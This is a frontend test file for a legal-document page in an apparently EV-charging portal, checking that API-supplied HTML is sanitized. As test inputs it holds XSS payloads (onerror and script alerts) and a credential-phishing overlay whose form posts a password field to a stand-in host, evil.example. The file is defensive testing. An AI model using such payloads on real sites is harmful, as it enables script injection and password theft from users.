// Copyright (c) 2024-2026 EVtivity. All rights reserved.
// SPDX-License-Identifier: BUSL-1.1

import { afterEach, describe, expect, it, vi } from 'vitest';
import { cleanup, render, screen } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { MemoryRouter, Route, Routes } from 'react-router';

const { getMock } = vi.hoisted(() => ({ getMock: vi.fn() }));

vi.mock('@/lib/api', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/api')>()),
  api: { get: getMock },
}));

vi.mock('react-i18next', () => ({
  initReactI18next: { type: '3rdParty', init: () => undefined },
  useTranslation: () => ({ t: (key: string) => key, i18n: { language: 'de' } }),
}));

vi.mock('@/components/AuthBranding', () => ({
  AuthBranding: () => null,
  AuthFooter: () => null,
  useAuthBranding: () => ({ companyName: null, companyLogo: null, branding: undefined }),
}));

import { ApiError } from '@/lib/api';
import { LegalDocument } from '../LegalDocument';

function renderPage(path: string): void {
  render(
    <QueryClientProvider
      client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
    >
      <MemoryRouter initialEntries={[path]}>
        <Routes>
          <Route path="/legal/:key" element={<LegalDocument />} />
        </Routes>
      </MemoryRouter>
    </QueryClientProvider>,
  );
}

afterEach(() => {
  cleanup();
  getMock.mockReset();
});

describe('LegalDocument (/legal/:key)', () => {
  it('shows the name as the title and the sanitized text in the UI language', async () => {
    getMock.mockResolvedValue({
      key: 'charging_rules',
      name: 'Laderegeln',
      html: '<p>Rules text</p><img src="x" onerror="alert(1)"><script>alert(2)</script>',
      version: 1,
      publishedAt: '2026-12-05T09:00:00.000Z',
    });
    renderPage('/legal/charging_rules');
    expect(await screen.findByRole('heading', { level: 1, name: 'Laderegeln' })).toBeTruthy();
    expect(screen.getByText('Rules text')).toBeTruthy();
    expect(getMock).toHaveBeenCalledWith('/v1/portal/content/charging_rules?lang=de');
    const article = screen.getByTestId('legal-document');
    expect(article.querySelector('script')).toBeNull();
    expect(article.querySelector('img')).toBeNull();
  });

  it('strips forms, password inputs and inline styles (AF-M1)', async () => {
    getMock.mockResolvedValue({
      key: 'charging_rules',
      name: 'Laderegeln',
      html:
        '<p>Rules text</p><div style="position:fixed;inset:0"><style>body *{visibility:hidden}</style>' +
        '<form action="https://evil.example/c" method="post"><input type="password" name="pw">' +
        '<button>Sign In</button></form></div>',
      version: 1,
      publishedAt: '2026-12-05T09:00:00.000Z',
    });
    renderPage('/legal/charging_rules');
    expect(await screen.findByText('Rules text')).toBeTruthy();
    const article = screen.getByTestId('legal-document');
    expect(article.querySelector('form')).toBeNull();
    expect(article.querySelector('input[type="password"]')).toBeNull();
    expect(article.querySelector('button, style, [style]')).toBeNull();
  });

  it('shows not found for an archived, unknown or unpublished document', async () => {
    getMock.mockRejectedValue(
      new ApiError(404, { error: 'Legal document not found', code: 'LEGAL_DOCUMENT_NOT_FOUND' }),
    );
    renderPage('/legal/old_rules');
    expect(await screen.findByText('errors.LEGAL_DOCUMENT_NOT_FOUND')).toBeTruthy();
    expect(screen.queryByTestId('legal-document')).toBeNull();
    expect(screen.queryByTestId('error-state')).toBeNull();
    // A missing document is not asked for again.
    expect(getMock).toHaveBeenCalledTimes(1);
  });

  it('offers a retry when the document cannot be read', async () => {
    getMock.mockRejectedValue(new ApiError(503, { error: 'down' }));
    renderPage('/legal/charging_rules');
    // The page retries a failed read once (with the query's back-off) before it shows the error.
    expect(await screen.findByTestId('error-state', {}, { timeout: 5000 })).toBeTruthy();
    expect(getMock).toHaveBeenCalledTimes(2);
    expect(screen.queryByText('errors.LEGAL_DOCUMENT_NOT_FOUND')).toBeNull();
  });
});
